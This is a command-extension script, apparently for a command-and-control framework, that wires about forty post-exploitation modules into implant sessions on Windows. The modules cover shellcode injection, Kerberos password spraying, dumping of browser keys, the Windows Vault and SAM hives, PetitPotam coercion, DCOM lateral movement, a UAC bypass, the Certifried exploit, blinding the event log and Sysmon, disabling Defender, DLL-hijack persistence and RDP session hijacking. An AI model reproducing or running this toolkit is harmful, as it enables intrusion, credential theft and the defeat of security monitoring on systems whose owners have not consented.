var metadata = {
    name: "Custom-BOFs",
    description: "Custom BOF toolkit — ported from Cobalt Strike + PRTyPlease"
};

var path = ax.script_dir();

// ===================== Injection =====================

var cmd_cthreadhijack = ax.create_command("cthreadhijack", "Thread hijacking shellcode injection into remote process", "cthreadhijack -p 1234 -s /path/to/shellcode.bin");
cmd_cthreadhijack.addArgInt("pid", true, "Target process ID");
cmd_cthreadhijack.addArgFile("shellcode", true, "Path to shellcode .bin file on operator machine");
cmd_cthreadhijack.setPreHook(function(id, cmdline, parsed_json) {
    let bof_params = ax.bof_pack("int,bytes", [parsed_json["pid"], parsed_json["shellcode"]]);
    let bof_path = path + "injection/cThreadHijack.x64.o";
    ax.execute_alias(id, cmdline, `execute bof "${bof_path}" ${bof_params}`, "BOF: thread hijack injection");
});

var cmd_staticsyscallsinject = ax.create_command("syscalls-inject", "Shellcode injection via static syscalls (NtCreateThreadEx)", "syscalls-inject -p 1234 -s /path/to/shellcode.bin");
cmd_staticsyscallsinject.addArgInt("pid", true, "Target process ID");
cmd_staticsyscallsinject.addArgFile("shellcode", true, "Path to shellcode .bin file on operator machine");
cmd_staticsyscallsinject.setPreHook(function(id, cmdline, parsed_json) {
    let bof_params = ax.bof_pack("int,bytes", [parsed_json["pid"], parsed_json["shellcode"]]);
    let bof_path = path + "injection/StaticSyscallsInject.x64.o";
    ax.execute_alias(id, cmdline, `execute bof "${bof_path}" ${bof_params}`, "BOF: static syscall injection");
});

var cmd_dynsyscallsinject = ax.create_command("dynsyscalls-inject", "Shellcode injection via dynamic syscall resolution from on-disk ntdll", "dynsyscalls-inject -p 1234 -s /path/to/shellcode.bin");
cmd_dynsyscallsinject.addArgInt("pid", true, "Target process ID");
cmd_dynsyscallsinject.addArgFile("shellcode", true, "Path to shellcode .bin file on operator machine");
cmd_dynsyscallsinject.setPreHook(function(id, cmdline, parsed_json) {
    let bof_params = ax.bof_pack("int,bytes", [parsed_json["pid"], parsed_json["shellcode"]]);
    let bof_path = path + "injection/SyscallsInject.x64.o";
    ax.execute_alias(id, cmdline, `execute bof "${bof_path}" ${bof_params}`, "BOF: dynamic syscall injection");
});

// ===================== Kerberos =====================

var cmd_tgtdeleg = ax.create_command("tgtdeleg-standalone", "TGT delegation trick — standalone implementation", "tgtdeleg-standalone");
cmd_tgtdeleg.setPreHook(function(id, cmdline, parsed_json) {
    let bof_path = path + "kerberos/tgtdelegation." + ax.arch(id) + ".o";
    ax.execute_alias(id, cmdline, `execute bof "${bof_path}"`, "BOF: TGT delegation");
});

// ===================== Credential Access =====================

var cmd_sprayad = ax.create_command("sprayad", "Kerberos password spraying (evades 4625, generates 4771)", "sprayad -d DOMAIN.COM -u users.txt -p Password1");
cmd_sprayad.addArgFlagString("-d", "domain", "", "Target domain");
cmd_sprayad.addArgFlagString("-u", "userlist", "", "Path to user list file on target");
cmd_sprayad.addArgFlagString("-p", "password", "", "Password to spray");
cmd_sprayad.setPreHook(function(id, cmdline, parsed_json) {
    let bof_params = ax.bof_pack("str,str,str", [parsed_json["domain"], parsed_json["userlist"], parsed_json["password"]]);
    let bof_path = path + "credaccess/SprayAD.x64.o";
    ax.execute_alias(id, cmdline, `execute bof "${bof_path}" ${bof_params}`, "BOF: AD password spray");
});

var cmd_credenum = ax.create_command("credenum", "Enumerate saved credentials via Windows Credential Manager", "credenum");
cmd_credenum.setPreHook(function(id, cmdline, parsed_json) {
    let bof_path = path + "credaccess/CredEnum.x64.o";
    ax.execute_alias(id, cmdline, `execute bof "${bof_path}"`, "BOF: enumerate credentials");
});

var cmd_chromiumkeydump = ax.create_command("chromium-keydump", "Extract Chromium browser master encryption key", "chromium-keydump");
cmd_chromiumkeydump.setPreHook(function(id, cmdline, parsed_json) {
    let bof_path = path + "chromium/ChromiumKeyDump.x64.o";
    ax.execute_alias(id, cmdline, `execute bof "${bof_path}"`, "BOF: dump Chromium keys");
});

var cmd_windowsvault = ax.create_command("windowsvault", "Dump Windows Vault credentials (Edge/IE stored passwords)", "windowsvault");
cmd_windowsvault.setPreHook(function(id, cmdline, parsed_json) {
    let bof_path = path + "standalone/WindowsVault.x64.o";
    ax.execute_alias(id, cmdline, `execute bof "${bof_path}"`, "BOF: dump Windows Vault");
});

var cmd_regsave = ax.create_command("regsave", "Save SAM/SYSTEM/SECURITY registry hives to disk", "regsave -h SAM -o C:\\temp\\sam");
cmd_regsave.addArgFlagString("-h", "hive", "", "Hive name: SAM, SYSTEM, or SECURITY");
cmd_regsave.addArgFlagString("-o", "outpath", "", "Output file path on target");
cmd_regsave.setPreHook(function(id, cmdline, parsed_json) {
    let bof_params = ax.bof_pack("wstr,wstr", [parsed_json["hive"], parsed_json["outpath"]]);
    let bof_path = path + "standalone/BOF-RegSave.x64.o";
    ax.execute_alias(id, cmdline, `execute bof "${bof_path}" ${bof_params}`, "BOF: save registry hive");
});

// ===================== Lateral Movement =====================

var cmd_petitpotam = ax.create_command("petitpotam", "NTLM relay coercion via EfsRpcOpenFileRaw", "petitpotam -l \\\\attacker\\share -t target.domain.com");
cmd_petitpotam.addArgFlagString("-l", "listener", "", "Listener UNC path");
cmd_petitpotam.addArgFlagString("-t", "target", "", "Target hostname");
cmd_petitpotam.setPreHook(function(id, cmdline, parsed_json) {
    let bof_params = ax.bof_pack("wstr,wstr", [parsed_json["listener"], parsed_json["target"]]);
    let bof_path = path + "lateral/PetitPotam.x64.o";
    ax.execute_alias(id, cmdline, `execute bof "${bof_path}" ${bof_params}`, "BOF: PetitPotam coercion");
});

var cmd_dcom_lateral = ax.create_command("dcom-lateral", "Lateral movement via IShellWindows DCOM (Explorer.exe)", "dcom-lateral -t target.domain.com -c \"cmd.exe /c whoami\"");
cmd_dcom_lateral.addArgFlagString("-t", "target", "", "Target hostname");
cmd_dcom_lateral.addArgFlagString("-c", "command", "", "Command to execute");
cmd_dcom_lateral.setPreHook(function(id, cmdline, parsed_json) {
    let bof_params = ax.bof_pack("wstr,wstr", [parsed_json["target"], parsed_json["command"]]);
    let bof_path = path + "standalone/DCOM-LateralMovement.x64.o";
    ax.execute_alias(id, cmdline, `execute bof "${bof_path}" ${bof_params}`, "BOF: DCOM lateral movement");
});

// ===================== Privilege Escalation =====================

var cmd_cmstplua = ax.create_command("uacbypass-cmstplua", "UAC bypass via CMSTPLUA COM object", "uacbypass-cmstplua -c \"cmd.exe /c whoami\"");
cmd_cmstplua.addArgFlagString("-c", "command", "", "Command to execute elevated");
cmd_cmstplua.setPreHook(function(id, cmdline, parsed_json) {
    let bof_params = ax.bof_pack("wstr", [parsed_json["command"]]);
    let bof_path = path + "standalone/cmstplua-uac-bypass.x64.o";
    ax.execute_alias(id, cmdline, `execute bof "${bof_path}" ${bof_params}`, "BOF: CMSTPLUA UAC bypass");
});

var cmd_certifried = ax.create_command("certifried", "CVE-2022-26923 — AD CS machine account cert exploit", "certifried");
cmd_certifried.setPreHook(function(id, cmdline, parsed_json) {
    let bof_path = path + "privesc/CVE-2022-26923.x64.o";
    ax.execute_alias(id, cmdline, `execute bof "${bof_path}"`, "BOF: Certifried exploit");
});

// ===================== Evasion =====================

var cmd_blindeventlog = ax.create_command("blindeventlog", "Patch event log service threads to blind logging", "blindeventlog");
cmd_blindeventlog.setPreHook(function(id, cmdline, parsed_json) {
    let bof_path = path + "operatorskit/BlindEventlog.x64.o";
    ax.execute_alias(id, cmdline, `execute bof "${bof_path}"`, "BOF: blind event log");
});

var cmd_silencesysmon = ax.create_command("silencesysmon", "Unload Sysmon driver minifilter", "silencesysmon");
cmd_silencesysmon.setPreHook(function(id, cmdline, parsed_json) {
    let bof_path = path + "operatorskit/SilenceSysmon.x64.o";
    ax.execute_alias(id, cmdline, `execute bof "${bof_path}"`, "BOF: silence Sysmon");
});

var cmd_enumsysmon = ax.create_command("enumsysmon", "Enumerate Sysmon configuration and rules", "enumsysmon");
cmd_enumsysmon.setPreHook(function(id, cmdline, parsed_json) {
    let bof_path = path + "operatorskit/EnumSysmon.x64.o";
    ax.execute_alias(id, cmdline, `execute bof "${bof_path}"`, "BOF: enumerate Sysmon");
});

var cmd_wdtoggle = ax.create_command("wdtoggle", "Toggle Windows Defender real-time protection", "wdtoggle");
cmd_wdtoggle.setPreHook(function(id, cmdline, parsed_json) {
    let bof_path = path + "evasion/WdToggle.x64.o";
    ax.execute_alias(id, cmdline, `execute bof "${bof_path}"`, "BOF: toggle Defender");
});

var cmd_addexclusion = ax.create_command("defender-exclude", "Add Windows Defender exclusion path", "defender-exclude -p C:\\Temp");
cmd_addexclusion.addArgFlagString("-p", "path", "", "Path to exclude");
cmd_addexclusion.setPreHook(function(id, cmdline, parsed_json) {
    let bof_params = ax.bof_pack("wstr", [parsed_json["path"]]);
    let bof_path = path + "operatorskit/AddExclusion.x64.o";
    ax.execute_alias(id, cmdline, `execute bof "${bof_path}" ${bof_params}`, "BOF: add Defender exclusion");
});

var cmd_delexclusion = ax.create_command("defender-unexclude", "Remove Windows Defender exclusion", "defender-unexclude -p C:\\Temp");
cmd_delexclusion.addArgFlagString("-p", "path", "", "Path to remove");
cmd_delexclusion.setPreHook(function(id, cmdline, parsed_json) {
    let bof_params = ax.bof_pack("wstr", [parsed_json["path"]]);
    let bof_path = path + "operatorskit/DelExclusion.x64.o";
    ax.execute_alias(id, cmdline, `execute bof "${bof_path}" ${bof_params}`, "BOF: remove Defender exclusion");
});

var cmd_enumexclusions = ax.create_command("defender-exclusions", "List current Defender exclusions", "defender-exclusions");
cmd_enumexclusions.setPreHook(function(id, cmdline, parsed_json) {
    let bof_path = path + "operatorskit/EnumExclusions.x64.o";
    ax.execute_alias(id, cmdline, `execute bof "${bof_path}"`, "BOF: list Defender exclusions");
});

var cmd_hidefile = ax.create_command("hidefile", "Set file attributes to hidden+system", "hidefile -f C:\\Temp\\payload.exe");
cmd_hidefile.addArgFlagString("-f", "filepath", "", "Path to file");
cmd_hidefile.setPreHook(function(id, cmdline, parsed_json) {
    let bof_params = ax.bof_pack("wstr", [parsed_json["filepath"]]);
    let bof_path = path + "operatorskit/HideFile.x64.o";
    ax.execute_alias(id, cmdline, `execute bof "${bof_path}" ${bof_params}`, "BOF: hide file");
});

var cmd_sleeper = ax.create_command("sleeper", "Prevent system sleep/screen lock (SetThreadExecutionState)", "sleeper");
cmd_sleeper.setPreHook(function(id, cmdline, parsed_json) {
    let bof_path = path + "evasion/Sleeper.x64.o";
    ax.execute_alias(id, cmdline, `execute bof "${bof_path}"`, "BOF: prevent idle lockout");
});

// ===================== Persistence =====================

var cmd_dllcomhijack = ax.create_command("com-hijack", "Setup COM object DLL hijacking persistence", "com-hijack -c {CLSID} -d C:\\path\\evil.dll");
cmd_dllcomhijack.addArgFlagString("-c", "clsid", "", "COM object CLSID");
cmd_dllcomhijack.addArgFlagString("-d", "dll_path", "", "Path to DLL payload");
cmd_dllcomhijack.setPreHook(function(id, cmdline, parsed_json) {
    let bof_params = ax.bof_pack("wstr,wstr", [parsed_json["clsid"], parsed_json["dll_path"]]);
    let bof_path = path + "operatorskit/DllComHijacking.x64.o";
    ax.execute_alias(id, cmdline, `execute bof "${bof_path}" ${bof_params}`, "BOF: COM DLL hijack");
});

var cmd_dllenvhijack = ax.create_command("env-hijack", "DLL search order hijacking via PATH env", "env-hijack -t target.exe -d evil.dll");
cmd_dllenvhijack.addArgFlagString("-t", "target_exe", "", "Target executable");
cmd_dllenvhijack.addArgFlagString("-d", "dll_path", "", "DLL payload path");
cmd_dllenvhijack.setPreHook(function(id, cmdline, parsed_json) {
    let bof_params = ax.bof_pack("wstr,wstr", [parsed_json["target_exe"], parsed_json["dll_path"]]);
    let bof_path = path + "operatorskit/DllEnvHijacking.x64.o";
    ax.execute_alias(id, cmdline, `execute bof "${bof_path}" ${bof_params}`, "BOF: PATH DLL hijack");
});

var cmd_addtask = ax.create_command("schtask-add", "Create a scheduled task", "schtask-add -n MyTask -c \"cmd.exe /c calc\" -t daily");
cmd_addtask.addArgFlagString("-n", "name", "", "Task name");
cmd_addtask.addArgFlagString("-c", "command", "", "Command to execute");
cmd_addtask.addArgFlagString("-t", "trigger", "", "Trigger type (daily, logon, startup)");
cmd_addtask.setPreHook(function(id, cmdline, parsed_json) {
    let bof_params = ax.bof_pack("wstr,wstr,wstr", [parsed_json["name"], parsed_json["command"], parsed_json["trigger"]]);
    let bof_path = path + "operatorskit/AddTaskScheduler.x64.o";
    ax.execute_alias(id, cmdline, `execute bof "${bof_path}" ${bof_params}`, "BOF: create scheduled task");
});

var cmd_deltask = ax.create_command("schtask-del", "Delete a scheduled task", "schtask-del -n MyTask");
cmd_deltask.addArgFlagString("-n", "name", "", "Task name");
cmd_deltask.setPreHook(function(id, cmdline, parsed_json) {
    let bof_params = ax.bof_pack("wstr", [parsed_json["name"]]);
    let bof_path = path + "operatorskit/DelTaskScheduler.x64.o";
    ax.execute_alias(id, cmdline, `execute bof "${bof_path}" ${bof_params}`, "BOF: delete scheduled task");
});

var cmd_addcert = ax.create_command("cert-add", "Add certificate to local store", "cert-add -s MY -f C:\\cert.pfx");
cmd_addcert.addArgFlagString("-s", "store", "", "Certificate store name (MY, ROOT, CA)");
cmd_addcert.addArgFlagString("-f", "cert_path", "", "Path to certificate file");
cmd_addcert.setPreHook(function(id, cmdline, parsed_json) {
    let bof_params = ax.bof_pack("wstr,wstr", [parsed_json["store"], parsed_json["cert_path"]]);
    let bof_path = path + "operatorskit/AddLocalCert.x64.o";
    ax.execute_alias(id, cmdline, `execute bof "${bof_path}" ${bof_params}`, "BOF: add local certificate");
});

var cmd_delcert = ax.create_command("cert-del", "Delete certificate from local store", "cert-del -s MY -t thumbprint");
cmd_delcert.addArgFlagString("-s", "store", "", "Certificate store name");
cmd_delcert.addArgFlagString("-t", "thumbprint", "", "Certificate thumbprint");
cmd_delcert.setPreHook(function(id, cmdline, parsed_json) {
    let bof_params = ax.bof_pack("wstr,wstr", [parsed_json["store"], parsed_json["thumbprint"]]);
    let bof_path = path + "operatorskit/DelLocalCert.x64.o";
    ax.execute_alias(id, cmdline, `execute bof "${bof_path}" ${bof_params}`, "BOF: delete local certificate");
});

// ===================== Recon =====================

var cmd_enumsecproducts = ax.create_command("enum-secproducts", "Enumerate installed security products (AV/EDR/FW)", "enum-secproducts");
cmd_enumsecproducts.setPreHook(function(id, cmdline, parsed_json) {
    let bof_path = path + "operatorskit/EnumSecProducts.x64.o";
    ax.execute_alias(id, cmdline, `execute bof "${bof_path}"`, "BOF: enumerate security products");
});

var cmd_enumrwx = ax.create_command("enum-rwx", "Enumerate RWX memory regions in processes", "enum-rwx");
cmd_enumrwx.setPreHook(function(id, cmdline, parsed_json) {
    let bof_path = path + "operatorskit/EnumRWX.x64.o";
    ax.execute_alias(id, cmdline, `execute bof "${bof_path}"`, "BOF: enumerate RWX regions");
});

var cmd_enumwsc = ax.create_command("enum-wsc", "Enumerate Windows Security Center provider status", "enum-wsc");
cmd_enumwsc.setPreHook(function(id, cmdline, parsed_json) {
    let bof_path = path + "operatorskit/EnumWSC.x64.o";
    ax.execute_alias(id, cmdline, `execute bof "${bof_path}"`, "BOF: enumerate WSC");
});

var cmd_enumdotnet = ax.create_command("enum-dotnet", "Enumerate installed .NET framework versions", "enum-dotnet");
cmd_enumdotnet.setPreHook(function(id, cmdline, parsed_json) {
    let bof_path = path + "operatorskit/EnumDotnet.x64.o";
    ax.execute_alias(id, cmdline, `execute bof "${bof_path}"`, "BOF: enumerate .NET versions");
});

var cmd_enumlib = ax.create_command("enum-lib", "List loaded DLLs in a process", "enum-lib -p 1234");
cmd_enumlib.addArgFlagInt("-p", "pid", "", 0);
cmd_enumlib.setPreHook(function(id, cmdline, parsed_json) {
    let bof_params = ax.bof_pack("int", [parsed_json["pid"]]);
    let bof_path = path + "operatorskit/EnumLib.x64.o";
    ax.execute_alias(id, cmdline, `execute bof "${bof_path}" ${bof_params}`, "BOF: enumerate loaded DLLs");
});

var cmd_enumcerts = ax.create_command("enum-certs", "Enumerate local certificate stores", "enum-certs");
cmd_enumcerts.setPreHook(function(id, cmdline, parsed_json) {
    let bof_path = path + "operatorskit/EnumLocalCert.x64.o";
    ax.execute_alias(id, cmdline, `execute bof "${bof_path}"`, "BOF: enumerate certificates");
});

var cmd_enumtasks = ax.create_command("enum-tasks", "Enumerate scheduled tasks", "enum-tasks");
cmd_enumtasks.setPreHook(function(id, cmdline, parsed_json) {
    let bof_path = path + "operatorskit/EnumTaskScheduler.x64.o";
    ax.execute_alias(id, cmdline, `execute bof "${bof_path}"`, "BOF: enumerate scheduled tasks");
});

var cmd_functionutil = ax.create_command("funcutil", "Compare ntdll function bytes on disk vs memory (detect hooks)", "funcutil -m ntdll.dll -f NtProtectVirtualMemory");
cmd_functionutil.addArgFlagString("-m", "module", "", "Module name (e.g. ntdll.dll)");
cmd_functionutil.addArgFlagString("-f", "function", "", "Function name");
cmd_functionutil.setPreHook(function(id, cmdline, parsed_json) {
    let bof_params = ax.bof_pack("str,str", [parsed_json["module"], parsed_json["function"]]);
    let bof_path = path + "standalone/FunctionUtil.x64.o";
    ax.execute_alias(id, cmdline, `execute bof "${bof_path}" ${bof_params}`, "BOF: analyze function stubs");
});

var cmd_rdphijack = ax.create_command("rdphijack", "RDP session hijacking — take over disconnected sessions", "rdphijack -s 3");
cmd_rdphijack.addArgFlagInt("-s", "session_id", "", 0);
cmd_rdphijack.setPreHook(function(id, cmdline, parsed_json) {
    let bof_params = ax.bof_pack("int", [parsed_json["session_id"]]);
    let bof_path = path + "standalone/RDPHijack.x64.o";
    ax.execute_alias(id, cmdline, `execute bof "${bof_path}" ${bof_params}`, "BOF: RDP session hijack");
});

// ===================== Utility =====================

var cmd_curl = ax.create_command("bof-curl", "HTTP client — make HTTP requests from agent", "bof-curl -m GET -u https://example.com");
cmd_curl.addArgFlagString("-m", "method", "", "HTTP method (GET, POST, PUT, DELETE)");
cmd_curl.addArgFlagString("-u", "url", "", "Target URL");
cmd_curl.addArgFlagString("-H", "headers", "", "Optional headers");
cmd_curl.addArgFlagString("-b", "body", "", "Optional request body");
cmd_curl.setPreHook(function(id, cmdline, parsed_json) {
    let args = [parsed_json["method"], parsed_json["url"]];
    let types = "str,str";
    if (parsed_json["headers"]) { types += ",str"; args.push(parsed_json["headers"]); }
    if (parsed_json["body"]) { types += ",str"; args.push(parsed_json["body"]); }
    let bof_params = ax.bof_pack(types, args);
    let bof_path = path + "standalone/Curl.x64.o";
    ax.execute_alias(id, cmdline, `execute bof "${bof_path}" ${bof_params}`, "BOF: HTTP request");
});

var cmd_loadlib = ax.create_command("loadlib", "Load a DLL into the agent process", "loadlib -d C:\\Windows\\System32\\amsi.dll");
cmd_loadlib.addArgFlagString("-d", "dll_path", "", "Path to DLL");
cmd_loadlib.setPreHook(function(id, cmdline, parsed_json) {
    let bof_params = ax.bof_pack("wstr", [parsed_json["dll_path"]]);
    let bof_path = path + "operatorskit/LoadLib.x64.o";
    ax.execute_alias(id, cmdline, `execute bof "${bof_path}" ${bof_params}`, "BOF: load DLL");
});

var cmd_lockscreen = ax.create_command("lockscreen", "Force workstation lock screen", "lockscreen");
cmd_lockscreen.setPreHook(function(id, cmdline, parsed_json) {
    let bof_path = path + "operatorskit/ForceLockScreen.x64.o";
    ax.execute_alias(id, cmdline, `execute bof "${bof_path}"`, "BOF: lock screen");
});

// ===================== Single Group — All Custom BOFs =====================

var grp_all = ax.create_commands_group("Custom-BOFs", [
    cmd_cthreadhijack, cmd_staticsyscallsinject, cmd_dynsyscallsinject,
    cmd_tgtdeleg,
    cmd_sprayad, cmd_credenum, cmd_chromiumkeydump, cmd_windowsvault, cmd_regsave,
    cmd_petitpotam, cmd_dcom_lateral,
    cmd_cmstplua, cmd_certifried,
    cmd_blindeventlog, cmd_silencesysmon, cmd_enumsysmon, cmd_wdtoggle,
    cmd_addexclusion, cmd_delexclusion, cmd_enumexclusions, cmd_hidefile, cmd_sleeper,
    cmd_dllcomhijack, cmd_dllenvhijack, cmd_addtask, cmd_deltask, cmd_addcert, cmd_delcert,
    cmd_enumsecproducts, cmd_enumrwx, cmd_enumwsc, cmd_enumdotnet,
    cmd_enumlib, cmd_enumcerts, cmd_enumtasks, cmd_functionutil, cmd_rdphijack,
    cmd_curl, cmd_loadlib, cmd_lockscreen
]);
ax.register_commands_group(grp_all, ["beacon", "gopher", "kharon"], ["windows"], []);
